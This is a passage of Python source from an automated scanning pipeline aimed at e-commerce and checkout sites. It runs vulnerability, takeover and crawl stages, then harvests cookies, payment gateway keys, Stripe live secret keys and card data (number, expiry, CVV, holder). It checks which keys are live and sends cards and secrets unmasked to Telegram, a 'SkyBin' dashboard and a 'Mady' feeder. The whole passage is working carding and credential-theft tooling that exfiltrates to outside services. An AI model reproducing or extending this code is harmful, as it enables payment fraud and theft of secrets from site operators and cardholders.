                                    f"⚠️ <b>Nuclei CVE Scan</b>\n"
                                    f"<code>{base_domain}</code>\n"
                                    f"Findings: {len(nuclei_result.findings)} "
                                    f"({nuclei_result.critical_count}C / {nuclei_result.high_count}H)\n"
                                )
                                if cve_list:
                                    msg += "CVEs: " + ", ".join(cve_list[:10]) + "\n"
                                for f in nuclei_result.findings[:5]:
                                    msg += f"  • <code>{f.template_id}</code> [{f.severity}] {f.matched_url}\n"
                                await self._report_dedup(url, "nuclei", base_domain, msg)
                                logger.info(
                                    f"[Nuclei] {base_domain}: {len(nuclei_result.findings)} findings "
                                    f"({nuclei_result.critical_count}C/{nuclei_result.high_count}H)"
                                )
                            self.db.add_seen_domain(cooldown_key)
                        except asyncio.TimeoutError:
                            logger.debug(f"Nuclei scan timed out for {domain}")
                        except Exception as e:
                            logger.debug(f"Nuclei scan failed: {e}")

                    async def _stage_takeover_scan():
                        """Step 1d (v9.11): Subdomain takeover detection."""
                        if not self.takeover_scanner:
                            return
                        if _has_query_params:
                            return  # Domain-level only
                        try:
                            takeover_results = await asyncio.wait_for(
                                self.takeover_scanner.scan_domain(domain),
                                timeout=30.0,
                            )
                            if takeover_results:
                                if hasattr(self, 'reporter') and self.reporter:
                                    self.reporter.stats.takeover_found += len(takeover_results)
                                result["subdomain_takeover"] = [
                                    {"subdomain": r.subdomain, "service": r.service,
                                     "cname": r.cname_target, "confidence": r.confidence,
                                     "severity": r.severity}
                                    for r in takeover_results
                                ]
                                for tr in takeover_results:
                                    _conf_bar = '█' * int(tr.confidence * 5) + '░' * (5 - int(tr.confidence * 5))
                                    await self._report_dedup(
                                        url, "takeover", f"{tr.subdomain}:{tr.service}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🏴 <b>Subdomain Takeover</b>\n\n"
                                        f"<b>Subdomain:</b> <code>{tr.subdomain}</code>\n"
                                        f"<b>Service:</b>   {tr.service}\n"
                                        f"<b>CNAME:</b>     <code>{tr.cname_target}</code>\n"
                                        f"<b>Type:</b>      {tr.takeover_type}\n\n"
                                        f"{_conf_bar} {tr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                        except asyncio.TimeoutError:
                            logger.debug(f"Takeover scan timed out for {domain}")
                        except Exception as e:
                            logger.debug(f"Takeover scan error: {e}")

                    # Fire all recon stages in parallel
                    await asyncio.gather(
                        _stage_port_scan(),
                        _stage_subdomain_enum(),
                        _stage_nuclei_scan(),
                        _stage_takeover_scan(),
                        return_exceptions=True,
                    )

                    # Step 2: Cookie Extraction
                    if self.config.cookie_extraction_enabled:
                        try:
                            jar = await asyncio.wait_for(
                                self.sqli_scanner.extract_cookies(url, session),
                                timeout=self.config.stage_timeout_cookies,
                            )
                            if jar.cookies:
                                result["cookies"] = {
                                    "all": jar.cookies,
                                    "session": jar.session_cookies,
                                    "auth": jar.auth_cookies,
                                    "b3": jar.b3_cookies,
                                }
                                # Store in DB
                                for name, value in jar.cookies.items():
                                    cookie_type = (
                                        "session"
                                        if any(name in sc for sc in jar.session_cookies)
                                        else "auth"
                                        if any(name in ac for ac in jar.auth_cookies)
                                        else "other"
                                    )
                                    self.db.add_cookie(url, name, value, cookie_type)

                                # Store b3 cookies specifically
                                for name, value in jar.b3_cookies.items():
                                    self.db.add_b3_cookie(url, name, value)

                                if jar.b3_cookies:
                                    logger.debug(
                                        f"B3 cookies found at {url}: {list(jar.b3_cookies.keys())}"
                                    )
                        except asyncio.TimeoutError:
                            logger.debug(f"Cookie extraction timed out for {url}")
                        except Exception as e:
                            logger.debug(f"Cookie extraction failed: {e}")

                    # ── v7.0 E.5: Parallel discovery batch (cookie hunter + ecom check) ──
                    async def _stage_cookie_hunter():
                        """Step 2b: Cookie Hunter — active B3 + gateway probing"""
                        if not (self.cookie_hunter and not _has_query_params):
                            return
                        try:
                            hunt_result = await asyncio.wait_for(
                                self.cookie_hunter.hunt_and_report(url, session),
                                timeout=self.config.stage_timeout_cookie_hunter,
                            )
                            if hunt_result.total_finds > 0:
                                result["cookie_hunt"] = {
                                    "b3": [
                                        {
                                            "name": f.cookie_name,
                                            "value": f.cookie_value,
                                            "source": f.source,
                                        }
                                        for f in hunt_result.b3_finds
                                    ],
                                    "gateway": [
                                        {
                                            "name": f.cookie_name,
                                            "value": f.cookie_value,
                                            "gateway": f.gateway,
                                            "source": f.source,
                                        }
                                        for f in hunt_result.gateway_finds
                                    ],
                                    "commerce": [
                                        {"name": f.cookie_name, "value": f.cookie_value}
                                        for f in hunt_result.commerce_finds
                                    ],
                                    "detected_gateways": hunt_result.detected_gateways,
                                }
                                self.reporter.stats.b3_cookies_found += len(hunt_result.b3_finds)
                                self.reporter.stats.gateway_cookies_found += len(hunt_result.gateway_finds)
                                self.reporter.stats.commerce_cookies_found += len(hunt_result.commerce_finds)
                        except asyncio.TimeoutError:
                            logger.debug(f"Cookie hunter timed out for {url}")
                        except Exception as e:
                            logger.debug(f"Cookie hunter failed: {e}")

                    async def _stage_ecom_check():
                        """Step 2c: E-commerce platform check"""
                        if not (self.ecom_checker and not _has_query_params):
                            return
                        try:
                            ecom_result = await asyncio.wait_for(
                                self.ecom_checker.check_and_report(url, session),
                                timeout=self.config.stage_timeout_ecommerce,
                            )
                            if ecom_result.total_findings > 0:
                                result["ecommerce"] = {
                                    "platform": ecom_result.primary_platform.name
                                    if ecom_result.primary_platform
                                    else None,
                                    "confidence": ecom_result.primary_platform.confidence
                                    if ecom_result.primary_platform
                                    else 0,
                                    "findings": len(ecom_result.findings),
                                    "gateways": [
                                        gf.data.get("gateway", "")
                                        for gf in ecom_result.gateway_plugins
                                    ],
                                    "secrets": len(ecom_result.secrets_found),
                                }
                                if (
                                    ecom_result.primary_platform
                                    and ecom_result.primary_platform.name.lower()
                                    == "shopify"
                                ):
                                    try:
                                        gw_list = [
                                            gf.data.get("gateway", "")
                                            for gf in ecom_result.gateway_plugins
                                        ]
                                        checkout = ""
                                        for f in ecom_result.findings:
                                            if (
                                                hasattr(f, "data")
                                                and "checkout" in str(f.data).lower()
                                            ):
                                                checkout = (
                                                    f.data.get("url", "")
                                                    if isinstance(f.data, dict)
                                                    else ""
                                                )
                                                break
                                        self.db.add_shopify_store(
                                            domain=domain,
                                            url=url,
                                            store_name=ecom_result.primary_platform.name,
                                            payment_gateway=", ".join(gw_list)
                                            if gw_list
                                            else "",
                                            checkout_url=checkout,
                                            platform_confidence=ecom_result.primary_platform.confidence,
                                            cookies_json="{}",
                                            findings_json=json.dumps(
                                                [
                                                    str(f)
                                                    for f in ecom_result.findings[:10]
                                                ]
                                            ),
                                        )
                                    except Exception as e:
                                        logger.debug(f"Shopify store persist error: {e}")
                        except asyncio.TimeoutError:
                            logger.debug(f"E-commerce check timed out for {url}")
                        except Exception as e:
                            logger.debug(f"E-commerce check failed: {e}")

                    # Fire cookie hunter + ecom check in parallel
                    await asyncio.gather(
                        _stage_cookie_hunter(),
                        _stage_ecom_check(),
                        return_exceptions=True,
                    )

                    # ── v8.7 Step 2d: Checkout Page Analysis ──
                    # Wire checkout_analyzer into pipeline — extract payment form endpoints,
                    # hidden fields, JS config keys, and injectable parameters
                    # v8.8: Run on ALL URLs (not just base URLs) — param URLs often ARE checkout pages
                    checkout_result = None
                    if self.checkout_analyzer:
                        try:
                            checkout_result = await asyncio.wait_for(
                                self.checkout_analyzer.analyze(url, session),
                                timeout=getattr(self.config, 'stage_timeout_checkout', 20),
                            )
                            if checkout_result and checkout_result.is_checkout:
                                result["checkout"] = {
                                    "gateways": checkout_result.gateways,
                                    "api_keys": len(checkout_result.api_keys),
                                    "hidden_fields": len(checkout_result.hidden_fields),
                                    "js_variables": len(checkout_result.js_variables),
                                    "post_endpoints": checkout_result.post_endpoints,
                                    "injectable_params": len(checkout_result.injectable_params),
                                    "confidence": checkout_result.confidence,
                                }
                                # Report gateway keys as secrets
                                for key_str in checkout_result.api_keys:
                                    gw, _, key_val = key_str.partition(":")
                                    if key_val:
                                        self.db.add_secret(
                                            url=url,
                                            secret_type=f"{gw}_key",
                                            key_name=f"{gw}_api_key",
                                            value=key_val,
                                            category="gateway_key",
                                            confidence=checkout_result.confidence,
                                        )
                                # Report JS variables (especially stripe secrets)
                                for js_var in checkout_result.js_variables:
                                    if "secret" in js_var.get("type", ""):
                                        _sev = "🔴 CRITICAL"
                                    else:
                                        _sev = "🟡"
                                    self.db.add_secret(
                                        url=url,
                                        secret_type=js_var["type"],
                                        key_name=js_var["type"],
                                        value=js_var["value"],
                                        category="checkout_js_config",
                                        confidence=0.95,
                                    )
                                # Build Telegram report for checkout findings
                                if checkout_result.gateways or checkout_result.api_keys:
                                    _gw_str = ", ".join(checkout_result.gateways) if checkout_result.gateways else "none"
                                    _msg = (
                                        f"💳 <b>Checkout Detected</b>\n"
                                        f"<code>{url}</code>\n\n"
                                        f"<b>Gateways:</b> {_gw_str}\n"
                                        f"<b>API Keys:</b> {len(checkout_result.api_keys)}\n"
                                        f"<b>Hidden Fields:</b> {len(checkout_result.hidden_fields)}\n"
                                        f"<b>JS Configs:</b> {len(checkout_result.js_variables)}\n"
                                        f"<b>POST Endpoints:</b> {len(checkout_result.post_endpoints)}\n"
                                        f"<b>Injectable Params:</b> {len(checkout_result.injectable_params)}\n"
                                        f"<b>Confidence:</b> {checkout_result.confidence:.0%}"
                                    )
                                    await self._report_dedup(url, "checkout", domain, _msg)

                                # Test for gateway misconfigurations
                                for gw in checkout_result.gateways:
                                    try:
                                        misconfig = await self.checkout_analyzer.test_gateway_misconfiguration(
                                            url, session, gw
                                        )
                                        if misconfig:
                                            result.setdefault("gateway_misconfig", []).append(misconfig)
                                            await self._report_dedup(
                                                url, "gateway_misconfig", f"{domain}:{gw}",
                                                f"⚠️ <b>Gateway Misconfiguration</b>\n"
                                                f"<code>{url}</code>\n"
                                                f"Gateway: {gw}\n"
                                                f"Issues: {json.dumps(misconfig['misconfigs'], indent=2)}"
                                            )
                                    except Exception as e:
                                        logger.debug(f"Gateway misconfig test error: {e}")
                        except asyncio.TimeoutError:
                            logger.debug(f"Checkout analysis timed out for {url}")
                        except Exception as e:
                            logger.debug(f"Checkout analysis failed: {e}")

                    # Step 3: Recursive Crawl + Secret Extraction
                    # BFS crawl discovers pages → extract secrets from each page in real time
                    # Crawl ALWAYS runs (for param URL discovery + SQLi), secret extraction is optional
                    crawl_result = None
                    discovered_param_urls: Set[str] = set()
                    secrets: list = []

                    # v8.7: Seed discovered_param_urls with checkout-discovered endpoints
                    if checkout_result and checkout_result.is_checkout:
                        for ep in checkout_result.post_endpoints:
                            if '?' in ep or '=' in ep:
                                discovered_param_urls.add(ep)
                        for ip in checkout_result.injectable_params:
                            if ip.get("url"):
                                discovered_param_urls.add(ip["url"])
                        if discovered_param_urls:
                            logger.info(
                                f"[Checkout→SQLi] Seeded {len(discovered_param_urls)} "
                                f"endpoints from checkout analysis for {domain}"
                            )

                    # v10d: Skip deep crawl if URL already has query params (saves 3-5s per URL)
                    _url_parsed = urlparse(url)
                    _url_has_params = bool(_url_parsed.query)
                    _skip_crawl_for_params = (
                        _url_has_params
                        and getattr(self.config, "skip_crawl_if_has_params", False)
                    )

                    if self.crawler and self.config.deep_crawl_enabled and not _skip_crawl_for_params:
                        # --- v3.9 Recursive Crawler ---
                        if self.config.secret_extraction_enabled:
                            async def _on_crawl_page(page: CrawlPage):
                                """Real-time secret extraction as pages are crawled."""
                                try:
                                    if page.html:
                                        page_secrets = (
                                            self.secret_extractor.extract_from_text(
                                                page.html,
                                                page.url,
                                            )
                                        )
                                        if page_secrets:
                                            secrets.extend(page_secrets)
                                except Exception as _cpe:
                                    logger.debug(f"Crawl page secret extraction error: {_cpe}")
                        else:
                            _on_crawl_page = None

                        # v8.8: Adaptive crawl depth — deeper for ecommerce/checkout sites
                        _is_ecom = bool(result.get("ecommerce")) or bool(checkout_result and checkout_result.is_checkout)
                        _crawl_depth = self.config.deep_crawl_max_depth if _is_ecom else min(self.config.deep_crawl_max_depth, 3)
                        _crawl_pages = self.config.deep_crawl_max_pages if _is_ecom else min(self.config.deep_crawl_max_pages, 50)
                        _crawl_timeout = self.config.stage_timeout_crawl * (3 if _is_ecom else 1)

                        try:
                            crawl_result = await asyncio.wait_for(
                                self.crawler.quick_crawl(
                                    url,
                                    session=session,
                                    max_depth=_crawl_depth,
                                    max_pages=_crawl_pages,
                                    on_page=_on_crawl_page,
                                ),
                                timeout=_crawl_timeout,
                            )
                        except asyncio.TimeoutError:
                            logger.debug(f"Crawl timed out for {url}")
                            crawl_result = None

                        # ── FlareSolverr fallback: if aiohttp got very few pages ──
                        if self.config.secret_extraction_enabled and getattr(self.config, 'flaresolverr_fallback', True) and crawl_result and crawl_result.total_fetched <= 2:
                            logger.debug(
                                f"[FlareFallback] aiohttp only got {crawl_result.total_fetched} pages "
                                f"for {url}, trying FlareSolverr crawl..."
                            )
                            try:
                                flare_result = await flaresolverr_crawl(
                                    seed_url=url,
                                    max_pages=_crawl_pages,
                                    max_depth=_crawl_depth,
                                )
                                if (
                                    flare_result.total_fetched
                                    > crawl_result.total_fetched
                                ):
                                    logger.info(
                                        f"[FlareFallback] FlareSolverr got {flare_result.total_fetched} pages "
                                        f"(vs aiohttp {crawl_result.total_fetched}), using FlareSolverr result"
                                    )
                                    # Run secret extraction on FlareSolverr-crawled pages
                                    for bp in flare_result.html_pages:
                                        if bp.html:
                                            page_secrets = self.secret_extractor.extract_from_text(
                                                bp.html,
                                                bp.url,
                                            )
                                            if page_secrets:
                                                secrets.extend(page_secrets)
                                    crawl_result = flare_result
                                else:
                                    logger.debug(
                                        "[FlareFallback] No improvement, keeping aiohttp result"
                                    )
                            except Exception as e:
                                logger.debug(
                                    f"[FlareFallback] FlareSolverr crawl failed: {e}"
                                )

                        if crawl_result:
                            discovered_param_urls.update(crawl_result.param_urls)  # v8.9: .update() preserves checkout-seeded URLs

                            # Store crawl cookies
                            for cname, cval in crawl_result.all_cookies.items():
                                if cname not in result.get("cookies", {}).get(
                                    "all", {}
                                ):
                                    self.db.add_cookie(url, cname, cval, "crawl")
                            for cname, cval in crawl_result.b3_cookies.items():
                                self.db.add_b3_cookie(url, cname, cval)
                                logger.info(f"🔵 B3 cookie via crawl: {cname} at {url}")

                            result["crawl"] = {
                                "pages_fetched": crawl_result.total_fetched,
                                "max_depth": crawl_result.max_depth_reached,
                                "urls_discovered": len(crawl_result.all_urls),
                                "param_urls": len(crawl_result.param_urls),
                                "forms": len(crawl_result.form_targets),
                                "cookies": len(crawl_result.all_cookies),
                                "b3_cookies": len(crawl_result.b3_cookies),
                            }
                            # v10f: Proactive browser cleanup after crawl to prevent orphan Chrome processes
                            if self.memory_monitor and self.memory_monitor.check() != "ok":
                                self.memory_monitor._kill_orphan_browsers()
                    elif self.config.secret_extraction_enabled:
                        # --- Fallback: flat deep_extract_site ---
                        scan_data = await self.secret_extractor.deep_extract_site(
                            url, session
                        )
                        secrets = (
                            scan_data.get("secrets", [])
                            if isinstance(scan_data, dict)
                            else scan_data
                        )

                    # ═══ v9.6: LLM false-positive validation ═══
                    if secrets:
                        try:
                            secrets = await self.secret_extractor.llm_validate_secrets(secrets)
                        except Exception as _llm_err:
                            logger.debug(f"[LLM] Secret validation skipped: {_llm_err}")

                    if secrets:
                            result["secrets"] = [
                                {
                                    "type": s.type,
                                    "name": s.key_name,
                                    "value": s.value,
                                    "category": s.category,
                                }
                                for s in secrets
                            ]

                            # ── v10g: Bundle card-category secrets into full card records ──
                            # Card numbers, expiry, CVV, and holder names are extracted
                            # as separate Secret objects. Correlate them here and fire
                            # report_card_data() so each card posts as a complete record
                            # (number | expiry | cvv) rather than being silently dropped.
                            _card_secrets = [s for s in secrets if s.category == "card"]
                            if _card_secrets:
                                _pan_types = {
                                    "visa_pan", "mastercard_pan", "amex_pan",
                                    "discover_pan", "jcb_pan", "unionpay_pan",
                                    "diners_pan", "card_json",
                                }
                                _pans = [s for s in _card_secrets if s.key_name in _pan_types]
                                _cvvs = [s for s in _card_secrets if s.key_name == "cvv_exposed"]
                                _expiries = [s for s in _card_secrets if s.key_name == "card_expiry"]
                                _holders = [s for s in _card_secrets if s.key_name == "cardholder"]

                                _card_records = []
                                if _pans:
                                    for i, pan in enumerate(_pans):
                                        # pan.value may be "PAN|expiry|cvv" when secret_extractor
                                        # captured adjacent context — split before building rec
                                        _pan_parts = (pan.value or "").split("|")
                                        _pan_number     = _pan_parts[0].strip()
                                        _pan_ctx_expiry = _pan_parts[1].strip() if len(_pan_parts) > 1 else ""
                                        _pan_ctx_cvv    = _pan_parts[2].strip() if len(_pan_parts) > 2 else ""
                                        rec = {
                                            "type": pan.type,
                                            "number": _pan_number,
                                        }
                                        # Expiry: context-embedded wins, then separate secret
                                        if _pan_ctx_expiry:
                                            rec["expiry"] = _pan_ctx_expiry
                                        elif i < len(_expiries):
                                            rec["expiry"] = _expiries[i].value
                                        elif _expiries:
                                            rec["expiry"] = _expiries[0].value
                                        # CVV: context-embedded wins, then separate secret
                                        if _pan_ctx_cvv:
                                            rec["cvv"] = _pan_ctx_cvv
                                        elif i < len(_cvvs):
                                            rec["cvv"] = _cvvs[i].value
                                        elif _cvvs:
                                            rec["cvv"] = _cvvs[0].value
                                        if i < len(_holders):
                                            rec["holder"] = _holders[i].value
                                        elif _holders:
                                            rec["holder"] = _holders[0].value
                                        _card_records.append(rec)
                                else:
                                    # No PAN but have CVV/expiry fragments — still report
                                    rec = {}
                                    if _cvvs:
                                        rec["cvv"] = _cvvs[0].value
                                    if _expiries:
                                        rec["expiry"] = _expiries[0].value
                                    if _holders:
                                        rec["holder"] = _holders[0].value
                                    if rec:
                                        _card_records.append(rec)

                                if _card_records:
                                    # Store in found_cards and DB
                                    for rec in _card_records:
                                        self.found_cards.append({"url": url, **rec})
                                        try:
                                            self.db.add_card_data(url, {
                                                "card_number": rec.get("number", ""),
                                                "expiry": rec.get("expiry", ""),
                                                "cvv": rec.get("cvv", ""),
                                                "cardholder": rec.get("holder", ""),
                                                "source": "secret_extraction",
                                            })
                                        except Exception:
                                            pass
                                        # Post card to SkyBin dashboard
                                        if self.skybin_feeder:
                                            try:
                                                await self.skybin_feeder.post_card(url, rec)
                                            except Exception as _sb_c:
                                                logger.debug(f"SkyBin card post: {_sb_c}")
                                    # Post to Telegram via report_card_data
                                    try:
                                        await self.reporter.report_card_data(url, _card_records)
                                        logger.info(
                                            f"💳 Reported {len(_card_records)} card record(s) from {url[:60]}"
                                        )
                                    except Exception as _crd_e:
                                        logger.debug(f"Card report failed: {_crd_e}")

                            # Report each secret
                            for secret in secrets:
                                # Skip suppressed (noise/non-actionable) types
                                if secret.type in self.config.suppressed_secret_types:
                                    logger.debug(f"Suppressed secret type '{secret.type}' from {url[:50]}")
                                    continue

                                # v10g: Card-category secrets already bundled+reported above
                                if secret.category == "card":
                                    continue

                                # v10g: ML pre-send gate — filter before Telegram post
                                if self.ml_filter:
                                    try:
                                        _ml_secret_match = {
                                            "url": url,
                                            "type": secret.type,
                                            "value": secret.value,
                                            "confidence": getattr(secret, "confidence", 0.8),
                                            "key_name": getattr(secret, "key_name", ""),
                                            "category": secret.category,
                                        }
                                        _ml_fr = self.ml_filter.filter_secret(secret_match=_ml_secret_match)
                                        if not _ml_fr.is_positive:
                                            logger.debug(
                                                f"[ML-PreSend] Filtered {secret.type} from {url[:50]}"
                                            )
                                            continue
                                    except Exception as _ml_e:
                                        logger.debug(f"[ML-PreSend] Error (keeping secret): {_ml_e}")

                                if secret.category == "gateway":
                                    # Drop pure-noise types (object IDs, merchant numbers)
                                    if secret.type in _TRULY_SKIP_TYPES:
                                        logger.debug(f"[GW-Skip] Dropping noise key type {secret.type} from {url[:60]}")
                                        continue
                                    # ── Pre-validate gateway keys before reporting ──
                                    # If key_validator has a checker for this type,
                                    # validate first and only report if live.
                                    is_validated_live = None  # None = no validator
                                    if self.key_validator:
                                        detected = self.key_validator.detect_keys(secret.value)
                                        if detected:
                                            try:
                                                kv_result = await self.key_validator.validate_and_report(
                                                    detected[0]["type"],
                                                    detected[0]["value"],
                                                    source_url=url,
                                                )
                                                is_validated_live = kv_result.is_live
                                                if not kv_result.is_live:
                                                    logger.info(
                                                        f"🔴 Dead gateway key filtered: {secret.type} from {url[:50]}"
                                                    )
                                            except Exception as e:
                                                logger.debug(f"Gateway pre-validation failed: {e}")
                                                is_validated_live = None  # Fallback — treat as unvalidated

                                    # Only store in DB if live or unvalidated — purge dead keys
                                    if is_validated_live is not False:
                                        self.found_gateways.append(
                                            {
                                                "url": url,
                                                "type": secret.type,
                                                "value": secret.value,
                                                "time": datetime.now().isoformat(),
                                                "is_live": is_validated_live,
                                            }
                                        )
                                        self.db.add_gateway_key(
                                            url,
                                            secret.type,
                                            secret.value,
                                            source="secret_extraction",
                                            confidence=secret.confidence,
                                        )
                                    else:
                                        logger.info(
                                            f"🗑️ Purged dead gateway key from DB: {secret.type} from {url[:50]}"
                                        )

                                    # v9.1: Only report VALIDATED LIVE keys to Telegram
                                    # (validate_and_report already sent the message for live keys)
                                    if is_validated_live is True:
                                        pass  # Already reported by validate_and_report
                                    elif is_validated_live is None:
                                        # v10g: Post all unvalidated keys as-is, no threshold, no masking
                                        if self.reporter:
                                            try:
                                                await self.reporter.report_secret(
                                                    url,
                                                    secret.type,
                                                    getattr(secret, "key_name", secret.type),
                                                    secret.value,
                                                    secret.category,
                                                )
                                                logger.info(
                                                    f"🔑 Gateway posted: {secret.type} from {url[:50]}"
                                                )
                                            except Exception as _rep_e:
                                                logger.debug(f"Gateway report failed: {_rep_e}")
                                    # is_validated_live is False → dead key, skip Telegram

                                    # v9.1: Only feed VALIDATED LIVE gateways to Mady (no false positives)
                                    # PK types (_MADY_SKIP_TYPES) are validated/posted but never fed to mady
                                    should_feed_mady = is_validated_live is True and secret.type not in _MADY_SKIP_TYPES
                                    if self.mady_feeder and should_feed_mady:
                                        try:
                                            fed = self.mady_feeder.feed_gateway(
                                                url,
                                                secret.type,
                                                secret.value,
                                                extra={"confidence": secret.confidence,
                                                       "is_live": is_validated_live},
                                                source="gateway_secrets",
                                            )
                                            if fed:
                                                result["mady_fed"] = (
                                                    result.get("mady_fed", 0) + 1
                                                )
                                                logger.info(
                                                    f"🤖 Fed gateway to Mady: {secret.type} from {url[:50]}"
                                                )
                                        except Exception as e:
                                            logger.debug(f"Mady feed failed: {e}")
                                else:
                                    # ── Non-gateway secrets: validate if possible ──
                                    is_validated_live = None
                                    if self.key_validator:
                                        detected = self.key_validator.detect_keys(secret.value)
                                        if detected:
                                            try:
                                                kv_result = await self.key_validator.validate_and_report(
                                                    detected[0]["type"],
                                                    detected[0]["value"],
                                                    source_url=url,
                                                )
                                                is_validated_live = kv_result.is_live
                                                if not kv_result.is_live:
                                                    logger.info(
                                                        f"🔴 Dead secret filtered: {secret.type} from {url[:50]}"
                                                    )
                                            except Exception as e:
                                                logger.debug(f"Secret pre-validation failed: {e}")

                                    # Only store in DB if live or unvalidated — purge dead keys
                                    if is_validated_live is not False:
                                        self.found_secrets.append(
                                            {
                                                "url": url,
                                                "type": secret.type,
                                                "value": secret.value,
                                                "time": datetime.now().isoformat(),
                                                "is_live": is_validated_live,
                                            }
                                        )
                                        self.db.add_secret(
                                            url,
                                            secret.type,
                                            secret.key_name,
                                            secret.value,
                                            secret.category,
                                            secret.confidence,
                                        )
                                        # Post to SkyBin dashboard
                                        if self.skybin_feeder:
                                            try:
                                                await self.skybin_feeder.post_secret(
                                                    url, secret.type, secret.value,
                                                    category=secret.category,
                                                    key_name=secret.key_name,
                                                    confidence=secret.confidence,
                                                    is_live=is_validated_live,
                                                )
                                            except Exception as _sb_e:
                                                logger.debug(f"SkyBin secret post: {_sb_e}")
                                    else:
                                        logger.info(
                                            f"🗑️ Purged dead secret from DB: {secret.type} from {url[:50]}"
                                        )

                                    # Post all secrets to Telegram as-is, no threshold, no masking
                                    if is_validated_live is True:
                                        pass  # Already reported by validate_and_report
                                    elif is_validated_live is None:
                                        if self.reporter:
                                            try:
                                                await self.reporter.report_secret(
                                                    url,
                                                    secret.type,
                                                    getattr(secret, "key_name", secret.type),
                                                    secret.value,
                                                    secret.category,
                                                )
                                                logger.info(
                                                    f"🔓 Secret posted: {secret.type} from {url[:50]}"
                                                )
                                            except Exception as _rep_e:
                                                logger.debug(f"Secret report failed: {_rep_e}")
                                    # is_validated_live is False → dead, skip Telegram

                                    # v9.1: Only feed VALIDATED LIVE secrets to Mady (no false positives)
                                    if self.mady_feeder and is_validated_live is True:
                                        try:
                                            fed = self.mady_feeder.feed_gateway(
                                                url,
                                                secret.type,
                                                secret.value,
                                                extra={
                                                    "confidence": secret.confidence,
                                                    "category": secret.category,
                                                    "is_live": is_validated_live,
                                                },
                                                source="api_secrets",
                                            )
                                            if fed:
                                                result["mady_fed"] = (
                                                    result.get("mady_fed", 0) + 1
                                                )
                                        except Exception as e:
                                            logger.debug(f"mady_fed counter increment: {e}")

                    # ─── Step 3a-2: SK/PK Pairing for stripe_keys DB ──────────
                    if secrets:
                        try:
                            sk_lives = [
                                s.value
                                for s in secrets
                                if s.type == "stripe_sk"
                                and s.value.startswith("sk_live_")
                            ]
                            pk_lives = [
                                s.value
                                for s in secrets
                                if s.type == "stripe_pk"
                                and s.value.startswith("pk_live_")
                            ]
                            sk_tests = [
                                s.value
                                for s in secrets
                                if s.type == "stripe_sk"
                                and s.value.startswith("sk_test_")
                            ]
                            pk_tests = [
                                s.value
                                for s in secrets
                                if s.type == "stripe_pk"
                                and s.value.startswith("pk_test_")
                            ]
                            # Pair sk_live with pk_live  (1:1 or best-effort)
                            for i, sk in enumerate(sk_lives):
                                pk = (
                                    pk_lives[i]
                                    if i < len(pk_lives)
                                    else (pk_lives[0] if pk_lives else None)
                                )
                                self.db.add_stripe_key(
                                    domain=domain,
                                    url=url,
                                    sk_live=sk,
                                    pk_live=pk,
                                    sk_test=sk_tests[0] if sk_tests else None,
                                    pk_test=pk_tests[0] if pk_tests else None,
                                )
                            # If we only found pk_live without sk, still store
                            if pk_lives and not sk_lives:
                                for pk in pk_lives:
                                    self.db.add_stripe_key(
                                        domain=domain,
                                        url=url,
                                        sk_live=None,
                                        pk_live=pk,
                                    )
                        except Exception as e:
                            logger.debug(f"SK/PK pairing error: {e}")

                    # ─── Step 3b: JS Bundle Analysis ───────────────────────────
                    # Parse webpack/Next.js/Vite chunks for hidden API endpoints,
                    # secrets, page routes, GraphQL schemas, env vars, source maps
                    js_analysis_result = None
                    detected_framework = ""

                    if getattr(self.config, "js_analysis_enabled", True) and not _recon_budget_exceeded():
                        try:
                            # Pass cookies we've collected so far for auth'd JS fetching
                            collected_cookies = result.get("cookies", {}).get("all", {})
                            crawl_html = None
                            if (
                                crawl_result
                                and hasattr(crawl_result, "html_pages")
                                and crawl_result.html_pages
                            ):
                                crawl_html = (
                                    crawl_result.html_pages[0].html
                                    if crawl_result.html_pages
                                    else None
                                )

                            js_analysis_result = await asyncio.wait_for(
                                analyze_js_bundles(
                                    url,
                                    cookies=collected_cookies
                                    if collected_cookies
                                    else None,
                                    html_content=crawl_html,
                                ),
                                timeout=self.config.stage_timeout_js_analysis,
                            )
                            detected_framework = js_analysis_result.framework or ""

                            if (
                                js_analysis_result.api_endpoints
                                or js_analysis_result.secrets
                                or js_analysis_result.page_routes
                            ):
                                result["js_analysis"] = {
                                    "framework": detected_framework,
                                    "build_tool": js_analysis_result.build_tool,
                                    "js_files": js_analysis_result.js_files_analyzed,
                                    "js_bytes": js_analysis_result.total_js_bytes,
                                    "api_endpoints": len(
                                        js_analysis_result.api_endpoints
                                    ),
                                    "secrets": len(js_analysis_result.secrets),
                                    "routes": len(js_analysis_result.page_routes),
                                    "graphql": len(js_analysis_result.graphql_endpoints)
                                    if js_analysis_result.graphql_endpoints
                                    else 0,
                                    "websockets": len(js_analysis_result.websocket_urls)
                                    if js_analysis_result.websocket_urls
                                    else 0,
                                    "source_maps": len(js_analysis_result.source_maps)
                                    if js_analysis_result.source_maps
                                    else 0,
                                    "env_vars": len(js_analysis_result.env_vars)
                                    if js_analysis_result.env_vars
                                    else 0,
                                }

                                # Feed JS-discovered endpoints into param URL set for SQLi testing
                                base_parsed = urlparse(url)
                                base_domain = base_parsed.netloc

                                for ep in js_analysis_result.api_endpoints:
                                    ep_parsed = urlparse(ep.url)
                                    if (
                                        ep_parsed.netloc == base_domain
                                        or not ep_parsed.netloc
                                    ):
                                        full_ep = (
                                            ep.url
                                            if ep_parsed.netloc
                                            else f"{base_parsed.scheme}://{base_domain}{ep.url}"
                                        )
                                        discovered_param_urls.add(full_ep)

                                # Add page routes as URLs to test
                                for route in js_analysis_result.page_routes:
                                    if route.startswith("/"):
                                        discovered_param_urls.add(
                                            f"{base_parsed.scheme}://{base_domain}{route}"
                                        )

                                # JS-discovered secrets → into result + report
                                for s in js_analysis_result.secrets:
                                    secret_obj_type = getattr(
                                        s, "secret_type", "unknown"
                                    )
                                    secret_val = getattr(s, "value", "")
                                    secret_key = getattr(s, "key_name", "")
                                    secret_conf = getattr(s, "confidence", 0.5)

                                    # ── Pre-validate JS secrets before reporting ──
                                    js_is_live = None
                                    if self.key_validator:
                                        js_detected = self.key_validator.detect_keys(secret_val)
                                        if js_detected:
                                            try:
                                                kv_result = await self.key_validator.validate_and_report(
                                                    js_detected[0]["type"],
                                                    js_detected[0]["value"],
                                                    source_url=url,
                                                )
                                                js_is_live = kv_result.is_live
                                            except Exception as e:
                                                logger.debug(f"JS secret pre-validation failed: {e}")

                                    result["secrets"].append(
                                        {
                                            "type": secret_obj_type,
                                            "name": secret_key,
                                            "value": secret_val,
                                            "category": "js_bundle",
                                            "is_live": js_is_live,
                                        }
                                    )
                                    # Only store in DB if live or unvalidated — purge dead JS secrets
